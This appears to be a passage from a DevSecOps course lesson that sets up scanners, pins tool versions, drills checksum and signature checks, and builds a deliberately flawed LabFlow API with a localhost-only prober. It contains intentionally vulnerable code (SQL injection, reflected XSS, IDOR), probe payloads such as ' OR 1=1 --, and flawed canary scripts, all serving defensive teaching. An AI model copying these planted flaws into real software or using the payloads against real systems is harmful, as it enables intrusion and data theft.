<table><thead><tr><th>Tool</th><th>Question it answers</th><th>macOS (Homebrew)</th><th>First needed</th></tr></thead><tbody><tr><td>gitleaks</td><td>Is there a secret in my files or history?</td><td><code>brew install gitleaks</code></td><td>Ch. 2</td></tr>
<tr><td>Semgrep</td><td>Does my code contain a risky pattern?</td><td><code>brew install semgrep</code></td><td>Ch. 3</td></tr>
<tr><td>Trivy</td><td>Do my libraries, image or config have known problems?</td><td><code>brew install trivy</code></td><td>Ch. 4–5</td></tr>
<tr><td>Syft</td><td>What is inside this software?</td><td><code>brew tap anchore/syft</code> then <code>brew install syft</code></td><td>Ch. 7</td></tr>
<tr><td>cosign</td><td>Is this really the file the publisher signed?</td><td><code>brew install cosign</code></td><td>Ch. 7</td></tr>
<tr><td>ShellCheck, actionlint</td><td>Are my scripts and workflows written safely?</td><td><code>brew install shellcheck actionlint</code></td><td>Ch. 8</td></tr>
<tr><td>act</td><td>What happens if I run this workflow locally?</td><td><code>brew install act</code></td><td>Ch. 0</td></tr></tbody></table>
<p><strong>Windows and Linux.</strong> On Windows, the least painful route is WSL2 (a Linux environment inside Windows), then follow the Linux route: several scripts here are bash. Per the official pages: Semgrep installs with <code>pipx install semgrep</code> (Python 3.10 or newer) on all three systems; Syft also offers <code>winget install Anchore.syft</code>; gitleaks, Trivy and cosign publish ready binaries on their release pages; act lists several package managers on its installation page. Open the link cards at the end rather than copying an install line from a random blog.</p>
<div class="callout danger"><p><strong>The scanner was the way in — Trivy, March 2026</strong> (advisory GHSA-69fq-xp46-6x23, CVE-2026-33634). On 19/03/2026 a malicious Trivy <code>v0.69.4</code> was published, and most version tags of the <code>trivy-action</code> and <code>setup-trivy</code> GitHub Actions were repointed to credential-stealing code; on 22/03 malicious <code>0.69.5</code> and <code>0.69.6</code> images appeared on Docker Hub. The advisory lists images referenced by digest and the official Homebrew formula among the things not affected, and asks affected users to rotate every secret their pipeline could reach. Lesson: a security tool runs with your files and often with your secrets. Pin it like any other dependency.</p></div>
<p>One more thing to know: the gitleaks README now says the project is feature complete, with only security patches to come, and that its maintainer is moving on to another tool. It still works well for learning. The habit to take away is to read a tool’s front page before you depend on it.</p>
<h3>Step 3: write down the versions, then let a program compare</h3>
<p>When a teammate says “it passed on my machine”, the first question is <em>which version</em>. <code>tools.json</code> is the lab’s ingredient list. <code>pinned</code> is the version you expect (<strong>pinning</strong> = fixing an exact version instead of “newest”); <code>denied</code> is a list that must never run, here the three Trivy versions from the advisory. Empty strings are yours to fill in after installing.</p>
<p>File <code>tools.json</code>:</p>
<pre><code class="language-json">{
  "pinned": {
    "git": "",
    "gitleaks": "8.30.1",
    "shellcheck": "0.11.0",
    "actionlint": "1.7.12",
    "openssl": "",
    "act": "0.2.94",
    "semgrep": "",
    "trivy": "",
    "syft": "",
    "cosign": ""
  },
  "denied": {
    "trivy": ["0.69.4", "0.69.5", "0.69.6"]
  }
}</code></pre>
<p>File <code>check-tools.mjs</code>:</p>
<pre><code class="language-javascript">// Compare the tools on this machine with tools.json. Only asks for versions: installs nothing, scans nothing.
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const { pinned, denied } = JSON.parse(fs.readFileSync(new URL('./tools.json', import.meta.url), 'utf8'));
const versionArgs = {
  git: ['--version'], gitleaks: ['version'], shellcheck: ['--version'], actionlint: ['-version'],
  openssl: ['version'], act: ['--version'], semgrep: ['--version'], trivy: ['--version'],
  syft: ['version'], cosign: ['version'],
};

function versionOf(name) {
  try {
    const text = execFileSync(name, versionArgs[name], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] });
    return text.match(/&#92;d+&#92;.&#92;d+&#92;.&#92;d+/)?.[0] ?? '?';
  } catch {
    return null; // not on PATH, or it failed to run
  }
}

console.log('tool        status    found    pinned');
for (const [name, want] of Object.entries(pinned)) {
  const got = versionOf(name);
  let status = 'OK';
  if (got === null) status = 'MISSING';
  else if (denied[name]?.includes(got)) status = 'DENIED';
  else if (want === '') status = 'UNPINNED';
  else if (got !== want) status = 'DIFFERENT';
  console.log(&#96;&#36;{name.padEnd(11)} &#36;{status.padEnd(9)} &#36;{(got ?? '-').padEnd(8)} &#36;{want || '-'}&#96;);
}

// Docker: only check whether the command is on PATH, never call it
const onPath = (cmd) =&gt; (process.env.PATH ?? '').split(path.delimiter)
  .some((dir) =&gt; ['', '.exe'].some((ext) =&gt; fs.existsSync(path.join(dir, cmd + ext))));
console.log(&#96;docker      &#36;{onPath('docker') ? 'on PATH (daemon not checked)' : 'MISSING'}&#96;);</code></pre>
<pre><code class="language-bash">node check-tools.mjs</code></pre>
<div class="out">$ node check-tools.mjs
tool        status    found    pinned
git         UNPINNED  2.51.1   -
gitleaks    OK        8.30.1   8.30.1
shellcheck  OK        0.11.0   0.11.0
actionlint  OK        1.7.12   1.7.12
openssl     UNPINNED  4.1.0    -
act         OK        0.2.94   0.2.94
semgrep     MISSING   -        -
trivy       MISSING   -        -
syft        MISSING   -        -
cosign      MISSING   -        -
docker      on PATH (daemon not checked)
exit code: 0</div>
<p>Read it like a report card. <code>OK</code> matches; <code>UNPINNED</code> works but you have not written the version down; <code>MISSING</code> is not installed. The authoring machine really has no Semgrep, Trivy, Syft or cosign, so this lesson never shows their output. You need Node 22.18 or newer.</p>
<h3>Step 4: check a download before running it</h3>
<p>A <strong>checksum</strong> (hash: a short fingerprint computed from a file) changes completely if one byte changes. Publishers put these fingerprints in a list (<code>checksums.txt</code>). A <strong>signature</strong> is a separate value (here the file <code>checksums.sig</code>), made from the contents of that list with a private key only the publisher holds; the matching public key can check whether the list is exactly the one that was signed. This drill plays both publisher and attacker with real OpenSSL.</p>
<p>File <code>verify-download.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Drill: check a downloaded tool BEFORE running it. Every file and key here is a practice prop.
set -euo pipefail
work=tmp/download
rm -rf "$work" &amp;&amp; mkdir -p "$work" &amp;&amp; cd "$work"

# --- Publisher side ---
echo 'echo "scanner 1.0: 0 findings"' &gt; scanner.sh
openssl ecparam -name prime256v1 -genkey -noout -out publisher.key
openssl ec -in publisher.key -pubout -out publisher.pub 2&gt;/dev/null
openssl dgst -sha256 -r scanner.sh &gt; checksums.txt
openssl dgst -sha256 -sign publisher.key -out checksums.sig checksums.txt

# --- Downloader side: two questions ---
check() {
  if [ "$(openssl dgst -sha256 -r scanner.sh)" = "$(cat checksums.txt)" ]; then
    echo "  checksum : match"
  else
    echo "  checksum : MISMATCH"
  fi
  if openssl dgst -sha256 -verify publisher.pub -signature checksums.sig checksums.txt &gt;/dev/null 2&gt;&amp;1; then
    echo "  signature: valid"
  else
    echo "  signature: INVALID"
  fi
}

echo "1) file as published"
check

echo "2) attacker changes the file only"
echo 'echo "sending your environment somewhere"' &gt;&gt; scanner.sh
check

echo "3) attacker changes the file AND rewrites checksums.txt"
openssl dgst -sha256 -r scanner.sh &gt; checksums.txt
check

rm -f publisher.key</code></pre>
<pre><code class="language-bash">bash verify-download.sh</code></pre>
<div class="out">$ bash verify-download.sh
1) file as published
  checksum : match
  signature: valid
2) attacker changes the file only
  checksum : MISMATCH
  signature: valid
3) attacker changes the file AND rewrites checksums.txt
  checksum : match
  signature: INVALID
exit code: 0</div>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Case 1</span><span class="lz-t">Untouched</span><span class="lz-d">Both checks pass.</span></div>
<div class="lz-step"><span class="lz-k">Case 2</span><span class="lz-t">File swapped</span><span class="lz-d">The checksum notices. The signature is still “valid” because it checks the list, which has not changed; it says nothing about your download.</span></div>
<div class="lz-step"><span class="lz-k">Case 3</span><span class="lz-t">File and list swapped</span><span class="lz-d">The checksum is fooled. Only the signature notices.</span></div></div>
<p>So you need <strong>both</strong> questions: is the signature on the list valid, and does my file match the list? And the public key must come from somewhere the attacker cannot rewrite. Even then, if the attacker steals the publisher’s own release credentials, a malicious release can look properly published. That is why you also pin versions and avoid being the first to take a brand-new one.</p>
<p>cosign does the same job for real releases. The next block signs a practice file with a key pair; cosign asks you to set a password for the private key.</p>
<div class="callout warn"><p><strong>Signing with your own key is not “only on my machine”.</strong> With no extra flags, <code>cosign sign-blob --key</code> in cosign v2 and v3 also records the signature in <strong>Rekor</strong>, Sigstore’s public transparency log (a public, append-only record). The entry holds data such as the file’s hash, the signature and the public key, and it cannot be removed. cosign may print a privacy notice and ask for confirmation: read it, type <code>y</code> only if you accept a public record, otherwise answer no and nothing gets signed. Sign only a throw-away file, never anything from school or work.</p></div>
<pre><code class="language-bash">cosign version
cosign generate-key-pair
echo "practice" &gt; note.txt
cosign sign-blob --key cosign.key --bundle note.sigstore.json note.txt
cosign verify-blob --key cosign.pub --bundle note.sigstore.json note.txt</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no cosign) — on your machine you should see:</strong> two files <code>cosign.key</code> and <code>cosign.pub</code>, then (after you answer the confirmation prompt, if one appears) a bundle file, then a successful verification. Change one letter in <code>note.txt</code> and verify again: it must fail. Because of the public log, sign only throw-away files until chapter 7. <strong>Done when</strong> you have seen one success and one failure.</p></div>
<h3>Step 5: canaries — prove that each scanner can still shout</h3>
<p>Miners once took a canary underground: if the bird stopped singing, something was wrong even though nobody could see it. A <strong>canary</strong> test plants a known flaw on purpose and checks that the tool reports it. A smoke detector you have never tested is only decoration.</p>
<p>File <code>canary-secrets.mjs</code>:</p>
<pre><code class="language-javascript">// A "canary" for the secret scanner: plant a FAKE token and count whether gitleaks sees it.
import fs from 'node:fs';
import { randomBytes } from 'node:crypto';
import { spawnSync } from 'node:child_process';

const dir = 'tmp/canary';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(&#96;&#36;{dir}/project&#96;, { recursive: true });

// The fake token is assembled AT RUN TIME; it is not written in this source file
const abc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
const fake = 'gh' + 'p_' + [...randomBytes(36)].map((b) =&gt; abc[b % abc.length]).join('');
fs.writeFileSync(&#96;&#36;{dir}/project/config.js&#96;, &#96;export const token = "&#36;{fake}";&#92;n&#96;);

const ownRule = '[[rules]]&#92;nid = "labflow-key"&#92;nregex = "LABFLOW_[0-9]{8}"&#92;n';
const configs = {
  'built-in rules': null,
  'own config, no [extend]': ownRule,
  'own config + useDefault': &#96;[extend]&#92;nuseDefault = true&#92;n&#92;n&#36;{ownRule}&#96;,
  'broken config file': '[[rules]&#92;n',
};

for (const [label, toml] of Object.entries(configs)) {
  const args = ['dir', '--no-banner', '--redact', '--log-level', 'fatal', '--report-format', 'json', '--report-path', '-'];
  if (toml !== null) {
    fs.writeFileSync(&#96;&#36;{dir}/rules.toml&#96;, toml);
    args.push('--config', &#96;&#36;{dir}/rules.toml&#96;);
  }
  const r = spawnSync('gitleaks', [...args, &#96;&#36;{dir}/project&#96;], { encoding: 'utf8' });
  let found = 'no report';
  try { found = &#96;&#36;{JSON.parse(r.stdout).length} finding(s)&#96;; } catch { /* gitleaks died before writing a report */ }
  console.log(&#96;&#36;{label.padEnd(24)} exit=&#36;{r.status}  &#36;{found}&#96;);
}</code></pre>
<pre><code class="language-bash">node canary-secrets.mjs</code></pre>
<div class="out">$ node canary-secrets.mjs
built-in rules           exit=1  1 finding(s)
own config, no [extend]  exit=0  0 finding(s)
own config + useDefault  exit=1  1 finding(s)
broken config file       exit=1  no report
exit code: 0</div>
<p>The project holds the same fake token all four times. Only the configuration changed. <strong>Exit code</strong> is the number a program returns when it ends: CI treats 0 as green and anything else as red.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — one custom rule can switch off all the built-in ones.</strong> Row 2: your own <code>.gitleaks.toml</code> without <code>[extend] useDefault = true</code> replaces the default rules, so the scan is green with a token in plain sight. Row 4 is the mirror image: exit code 1 with <em>no report</em> means the scanner crashed, not that it found something. Keep a canary, and read the report, not only the colour.</p></div>
<p>Do the same for the two linters (a <strong>linter</strong> reads a file and points at suspicious writing). Both canary files are wrong on purpose.</p>
<p>File <code>canary/bad-workflow.yml</code>:</p>
<pre><code class="language-yaml">name: canary-bad
on: pull_request
jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - run: echo "testing &#36;{{ github.head_ref }}"
  publish:
    needs: [tets]
    runs-on: ubuntu-24.04
    steps:
      - run: echo "publish"</code></pre>
<p>File <code>canary/bad-script.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
cd $1
rm -rf $BUILD_DIR/cache</code></pre>
<pre><code class="language-bash">actionlint -no-color canary/bad-workflow.yml
shellcheck canary/bad-script.sh</code></pre>
<div class="out">$ actionlint -no-color canary/bad-workflow.yml
canary/bad-workflow.yml:7:32: "github.head_ref" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
  |
7 |       - run: echo "testing &#36;{{ github.head_ref }}"
  |                                ^~~~~~~~~~~~~~~
canary/bad-workflow.yml:8:3: job "publish" needs job "tets" which does not exist in this workflow [job-needs]
  |
8 |   publish:
  |   ^~~~~~~~
exit code: 1
$ shellcheck canary/bad-script.sh

In canary/bad-script.sh line 2:
cd $1
^---^ SC2164 (warning): Use 'cd ... || exit' or 'cd ... || return' in case cd fails.
   ^-- SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
cd "$1" || exit


In canary/bad-script.sh line 3:
rm -rf $BUILD_DIR/cache
       ^--------^ SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
rm -rf "$BUILD_DIR"/cache

For more information:
  https://www.shellcheck.net/wiki/SC2164 -- Use 'cd ... || exit' or 'cd ... |...
  https://www.shellcheck.net/wiki/SC2086 -- Double quote to prevent globbing ...
exit code: 1</div>
<p>actionlint caught two different things: <code>github.head_ref</code> (a branch name chosen by whoever opens the pull request) pasted into a shell command, and a <code>needs</code> that points to a job that does not exist. ShellCheck caught an unchecked <code>cd</code> followed by <code>rm -rf</code>: if <code>cd</code> fails, the delete runs somewhere else. Both exit with 1, as a gate needs.</p>
<h3>Step 6: your own target — a LabFlow API with three flaws</h3>
<p>LabFlow is the running project of this course: booking lab rooms. The mini version has three planted flaws. <strong>SQL injection</strong>: user text becomes part of the database command. <strong>Reflected XSS</strong> (cross-site scripting): user text comes back as HTML that a browser would execute. <strong>IDOR</strong> (insecure direct object reference): change the id in the address and read another person’s record.</p>
<div class="callout ok"><p>↪ Already covered: <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">SQL injection</a>, <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">the three kinds of XSS</a>, <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">IDOR / BOLA</a>. The core idea of all three fixes: keep data apart from commands, and check ownership on the server. Here the flaws are only <em>test material</em> for the pipeline.</p></div>
<p>File <code>app/handlers.mjs</code>:</p>
<pre><code class="language-javascript">// LabFlow mini — three flaws ON PURPOSE. Never put this file on a real server.
export function listRooms(db, name) {
  return db.prepare("SELECT name, floor FROM rooms WHERE hidden = 0 AND name LIKE '%" + name + "%'").all();
}

export function searchPage(q) {
  return '&lt;h1&gt;Results for ' + q + '&lt;/h1&gt;';
}

export function getBooking(db, id, userId) {
  return db.prepare('SELECT id, room, user_id, note FROM bookings WHERE id = ?').get(id);
}</code></pre>
<p>File <code>app/server.mjs</code>:</p>
<pre><code class="language-javascript">// Practice target server: listens on 127.0.0.1 only, fake in-memory data, exits after LAB_TTL seconds.
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';
import { listRooms, searchPage, getBooking } from './handlers.mjs';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE rooms (name TEXT, floor INTEGER, hidden INTEGER);
  INSERT INTO rooms VALUES ('Lab 301', 3, 0), ('Lab 402', 4, 0), ('Server room', 1, 1);
  CREATE TABLE bookings (id INTEGER PRIMARY KEY, room TEXT, user_id INTEGER, note TEXT);
  INSERT INTO bookings VALUES (1, 'Lab 301', 1, 'IoT project'), (2, 'Lab 402', 2, 'private note of user 2');
&#96;);

const server = http.createServer((req, res) =&gt; {
  const url = new URL(req.url, 'http://127.0.0.1');
  const send = (status, type, body) =&gt; {
    res.writeHead(status, { 'content-type': &#96;&#36;{type}; charset=utf-8&#96; });
    res.end(body);
  };
  try {
    if (url.pathname === '/rooms') {
      return send(200, 'application/json', JSON.stringify(listRooms(db, url.searchParams.get('name') ?? '')));
    }
    if (url.pathname === '/search') {
      return send(200, 'text/html', searchPage(url.searchParams.get('q') ?? ''));
    }
    const m = url.pathname.match(/^&#92;/bookings&#92;/(&#92;d+)$/);
    if (m) {
      // FAKE login for the exercise: it trusts the x-user header. A real app must NOT do this.
      const row = getBooking(db, Number(m[1]), Number(req.headers['x-user']));
      return row ? send(200, 'application/json', JSON.stringify(row)) : send(404, 'text/plain', 'not found');
    }
    send(404, 'text/plain', 'not found');
  } catch {
    send(500, 'text/plain', 'error');
  }
});

const port = Number(process.env.PORT ?? 20350);
server.listen(port, '127.0.0.1', () =&gt; console.log(&#96;listening on http://127.0.0.1:&#36;{port}&#96;));
setTimeout(() =&gt; process.exit(0), Number(process.env.LAB_TTL ?? 600) * 1000).unref();</code></pre>
<p><code>node:sqlite</code> is the SQLite built into Node, so nothing needs installing; on Node 22 it may print an “experimental” warning. The <strong>port</strong> (the door number of a network service) is 20350.</p>
<p><strong>DAST</strong> (dynamic application security testing) knocks on the door of a running app, like a tester trying every handle. The next file is a very small imitation: three requests and three expectations.</p>
<p>File <code>app/probe.mjs</code>:</p>
<pre><code class="language-javascript">// A HOME-MADE prober (a very small DAST simulation). Refuses any target that is not your own machine.
const target = new URL(process.argv[2] ?? 'http://127.0.0.1:20350');
if (!['127.0.0.1', 'localhost'].includes(target.hostname)) {
  console.log(&#96;refused: &#36;{target.hostname} is not this machine&#96;);
  process.exit(2);
}
console.log('MÔ PHỎNG (không phải OWASP ZAP thật) — quy tắc theo owasp.org/www-project-top-ten');

const get = async (path, headers = {}) =&gt; {
  const r = await fetch(new URL(path, target), { headers, signal: AbortSignal.timeout(3000) });
  return { status: r.status, body: await r.text() };
};
const rooms = async (name) =&gt; {
  const r = await get(&#96;/rooms?name=&#36;{encodeURIComponent(name)}&#96;);
  return r.status === 200 ? JSON.parse(r.body).map((x) =&gt; x.name) : [];
};

let findings = 0;
const report = (label, bad, evidence) =&gt; {
  if (bad) findings += 1;
  console.log(&#96;&#36;{bad ? 'FOUND' : 'clean'}  &#36;{label.padEnd(14)} &#36;{evidence}&#96;);
};

// Control check: the normal feature must still work
console.log(&#96;normal search "Lab" -&gt; &#36;{JSON.stringify(await rooms('Lab'))}&#96;);

const leaked = await rooms("' OR 1=1 --");
report('SQL injection', leaked.includes('Server room'), &#96;rooms returned: &#36;{JSON.stringify(leaked)}&#96;);

const page = await get(&#96;/search?q=&#36;{encodeURIComponent('&lt;i data-probe&gt;')}&#96;);
report('reflected XSS', page.body.includes('&lt;i data-probe&gt;'), &#96;body: &#36;{page.body}&#96;);

const other = await get('/bookings/2', { 'x-user': '1' });
report('IDOR', other.status === 200, &#96;user 1 reads booking 2 -&gt; HTTP &#36;{other.status}&#96;);

console.log(&#96;&#36;{findings} finding(s)&#96;);
process.exitCode = findings &gt; 0 ? 1 : 0;</code></pre>
<p>File <code>smoke.mjs</code>:</p>
<pre><code class="language-javascript">// Start the target, probe it, stop it. "--expect N": success when exactly N flaws are found.
import { spawn, spawnSync } from 'node:child_process';
import { once } from 'node:events';
import { fileURLToPath } from 'node:url';

const i = process.argv.indexOf('--expect');
const expected = i &gt; 0 ? Number(process.argv[i + 1]) : 0;
const port = process.env.PORT ?? '20350';
const file = (p) =&gt; fileURLToPath(new URL(p, import.meta.url));

const server = spawn(process.execPath, [file('./app/server.mjs')], {
  env: { ...process.env, PORT: port, LAB_TTL: '15' }, stdio: ['ignore', 'pipe', 'inherit'],
});
try {
  // Wait until the server says it is listening. If it dies first (port in use, say), stop: never probe some other server.
  const first = await Promise.race([once(server.stdout, 'data'), once(server, 'exit').then(() =&gt; null)]);
  if (first === null) throw new Error('server did not start (is the port in use?)');
  const r = spawnSync(process.execPath, [file('./app/probe.mjs'), &#96;http://127.0.0.1:&#36;{port}&#96;], { encoding: 'utf8' });
  process.stdout.write(r.stdout);
  const found = Number(r.stdout.match(/^(&#92;d+) finding&#92;(s&#92;)$/m)?.[1] ?? NaN);
  const ok = found === expected;
  console.log(&#96;expected &#36;{expected}, found &#36;{found} -&gt; &#36;{ok ? 'LAB OK' : 'LAB NOT OK'}&#96;);
  process.exitCode = ok ? 0 : 1;
} finally {
  server.kill();
}</code></pre>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">smoke.mjs</span><span class="lz-d">Starts the server and waits for “listening”.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">probe.mjs</span><span class="lz-d">Sends a normal request, then three hostile ones.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Compare</span><span class="lz-d">Findings equal <code>--expect</code> → exit 0.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Stop</span><span class="lz-d">The server is killed in <code>finally</code>, even after an error.</span></div></div>
<pre><code class="language-bash">node smoke.mjs --expect 3</code></pre>
<div class="out">$ node smoke.mjs --expect 3
MÔ PHỎNG (không phải OWASP ZAP thật) — quy tắc theo owasp.org/www-project-top-ten
normal search "Lab" -&gt; ["Lab 301","Lab 402"]
FOUND  SQL injection  rooms returned: ["Lab 301","Lab 402","Server room"]
FOUND  reflected XSS  body: &lt;h1&gt;Results for &lt;i data-probe&gt;&lt;/h1&gt;
FOUND  IDOR           user 1 reads booking 2 -&gt; HTTP 200
3 finding(s)
expected 3, found 3 -&gt; LAB OK
exit code: 0</div>
<p>The hidden “Server room” appeared, the probe tag came back unescaped, and user 1 read user 2’s booking. <code>LAB OK</code> means the target is as broken as it should be. Commit the broken version first (<code>git add . && git commit -m "lab: vulnerable target"</code>) so you can always get it back. Then patch <code>handlers.mjs</code> yourself. When stuck, compare with the reference fix:</p>
<p>File <code>app/handlers.fixed.mjs</code>:</p>
<pre><code class="language-javascript">// Reference fix: patch handlers.mjs yourself first; open this only when stuck.
export function listRooms(db, name) {
  return db.prepare("SELECT name, floor FROM rooms WHERE hidden = 0 AND name LIKE '%' || ? || '%'").all(name);
}

const entities = { '&amp;': '&amp;amp;', '&lt;': '&amp;lt;', '&gt;': '&amp;gt;', '"': '&amp;quot;', "'": '&amp;#39;' };
export function searchPage(q) {
  return '&lt;h1&gt;Results for ' + q.replace(/[&amp;&lt;&gt;"']/g, (c) =&gt; entities[c]) + '&lt;/h1&gt;';
}

export function getBooking(db, id, userId) {
  return db.prepare('SELECT id, room, user_id, note FROM bookings WHERE id = ? AND user_id = ?').get(id, userId);
}</code></pre>
<pre><code class="language-bash">cp app/handlers.fixed.mjs app/handlers.mjs
node smoke.mjs --expect 0</code></pre>
<div class="out">$ node smoke.mjs --expect 0
MÔ PHỎNG (không phải OWASP ZAP thật) — quy tắc theo owasp.org/www-project-top-ten
normal search "Lab" -&gt; ["Lab 301","Lab 402"]
clean  SQL injection  rooms returned: []
clean  reflected XSS  body: &lt;h1&gt;Results for &amp;lt;i data-probe&amp;gt;&lt;/h1&gt;
clean  IDOR           user 1 reads booking 2 -&gt; HTTP 404
0 finding(s)
expected 0, found 0 -&gt; LAB OK
exit code: 0</div>
<p>Look at the first line of each run: the normal search still returns both rooms. A fix that blocks everything would also give zero findings, so a security test always needs this <strong>control</strong> check. Afterwards restore the broken version with <code>git checkout app/handlers.mjs</code>: later chapters need the flaws.</p>
<p>The prober also refuses any address that is not your machine. This guard is part of the lab, not politeness:</p>
<pre><code class="language-bash">node app/probe.mjs http://example.com</code></pre>
<div class="out">$ node app/probe.mjs http://example.com
refused: example.com is not this machine
exit code: 2</div>
<h3>Step 7: bigger targets — OWASP Juice Shop and WebGoat</h3>
<p>Your mini API has three flaws you already know. <strong>Juice Shop</strong> (a Node.js web shop) and <strong>WebGoat</strong> (a Java app organised as lessons) are OWASP projects that are insecure on purpose and have far more to find. Chapter 6 points a real DAST scanner at them. You run them as <strong>containers</strong> (an app packaged with what it needs, run by Docker); if Docker is new, see <a href="/courses/docker/learn?lessonSlug=dk-0-2-cai-dat">installing Docker</a> first.</p>
<p>File <code>targets.compose.yml</code>:</p>
<pre><code class="language-yaml"># DAST practice targets. Published on 127.0.0.1 only: people on the same Wi-Fi cannot reach them.
services:
  juice-shop:
    image: bkimminich/juice-shop:v20.2.0
    ports:
      - "127.0.0.1:3000:3000"
  webgoat:
    image: webgoat/webgoat:v2026.5
    ports:
      - "127.0.0.1:8080:8080"
      - "127.0.0.1:9090:9090"</code></pre>
<pre><code class="language-bash">docker compose -f targets.compose.yml up -d juice-shop
docker compose -f targets.compose.yml ps
docker compose -f targets.compose.yml down</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (Docker is not used on the authoring machine) — on your machine you should see:</strong> Juice Shop at <code>http://127.0.0.1:3000</code>; for WebGoat start the <code>webgoat</code> service and open <code>http://127.0.0.1:8080/WebGoat</code> (its companion WebWolf uses 9090). In the output of <code>ps</code>, every published port must start with <code>127.0.0.1</code>. If an image tag is not found, take the current one from the image’s tag page and write it into the file. <strong>Done when</strong> the page opens, and <code>down</code> removes it.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — “<code>-p 3000:3000</code>” opens your broken app to the whole network.</strong> Without an address in front, Docker publishes the port on all network interfaces. On shared Wi-Fi, strangers could use an app designed to be hacked, inside your machine. Always write <code>127.0.0.1:3000:3000</code>. WebGoat’s own README warns that the machine is very vulnerable while it runs. Stop it when you finish.</p></div>
<h3>Step 8: first contact with the other scanners</h3>
<p>A Semgrep <strong>rule</strong> is a description of a code shape to look for. This one says: any call to <code>prepare</code> whose argument is built with <code>+</code>. Chapter 3 teaches the syntax properly.</p>
<p>File <code>rules/lab-semgrep.yml</code>:</p>
<pre><code class="language-yaml">rules:
  - id: lab-sql-concat
    languages: [javascript]
    severity: ERROR
    message: SQL text is built by concatenation; pass values as parameters instead.
    pattern: $DB.prepare($LEFT + $RIGHT)</code></pre>
<pre><code class="language-bash">semgrep --version
semgrep scan --config rules/lab-semgrep.yml --metrics=off --error app/handlers.mjs
trivy fs --scanners secret,misconfig .
syft dir:. -o cyclonedx-json &gt; sbom.json</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Semgrep, Trivy or Syft) — on your machine you should see:</strong> Semgrep should report the concatenated query in <code>listRooms</code> and, because of <code>--error</code>, exit with 1; run it on <code>handlers.fixed.mjs</code> and expect no finding (if the real result differs, that is a lesson about rules, keep it for chapter 3). <code>--metrics=off</code> stops usage statistics. Trivy downloads its check data on first use. Syft writes a JSON file; <code>dso-lab</code> has no libraries yet, so the component list can be nearly empty. <strong>Done when</strong> <code>node check-tools.mjs</code> shows none of the four as MISSING.</p></div>
<p>If you want to see these tools in a web-security setting, <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">ZAP, Semgrep and CodeQL</a> introduces them; this course wires them into gates.</p>
<h3>Step 9: the workflow, and act to try it locally</h3>
<p>A <strong>workflow</strong> is a YAML file that tells GitHub Actions what to run and when; a <strong>job</strong> is a group of steps on one fresh machine. This one has two jobs. Notice three safety habits from the start: <code>permissions: contents: read</code> (the job’s token may only read), actions pinned to a full commit <strong>SHA</strong> (a commit’s unique id; a tag can be moved, a SHA cannot), and a downloaded tool checked against a checksum written in the file.</p>
<p>File <code>.github/workflows/lab.yml</code>:</p>
<pre><code class="language-yaml">name: lab
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  target:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: '22'
      - name: The practice target is alive and still has its 3 planted flaws
        run: node smoke.mjs --expect 3

  secrets:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          fetch-depth: 0
          persist-credentials: false
      - name: Install gitleaks with a pinned checksum
        env:
          VERSION: '8.30.1'
          SHA256: '551f6fc83ea457d62a0d98237cbad105af8d557003051f41f3e7ca7b3f2470eb'
        run: |
          file="gitleaks_&#36;{VERSION}_linux_x64.tar.gz"
          curl -sSfLO "https://github.com/gitleaks/gitleaks/releases/download/v&#36;{VERSION}/&#36;{file}"
          echo "&#36;{SHA256}  &#36;{file}" | sha256sum -c -
          tar -xzf "$file" -C "$RUNNER_TEMP" gitleaks
      - name: Scan the whole history
        run: '"$RUNNER_TEMP/gitleaks" git --no-banner --redact .'</code></pre>
<p>For your PetClinic fork, copy this one to <code>.github/workflows/lab-java.yml</code> <em>in the fork</em>:</p>
<p>File <code>java-fork/lab-java.yml</code>:</p>
<pre><code class="language-yaml">name: lab-java
on:
  pull_request:
  workflow_dispatch:

permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-java@d1374f8ac74474200d16ef8ecee22c7ae7a51880 # v6.3.0
        with:
          distribution: temurin
          java-version: '17'
          cache: maven
      - run: ./mvnw -B -ntp -DskipTests package</code></pre>
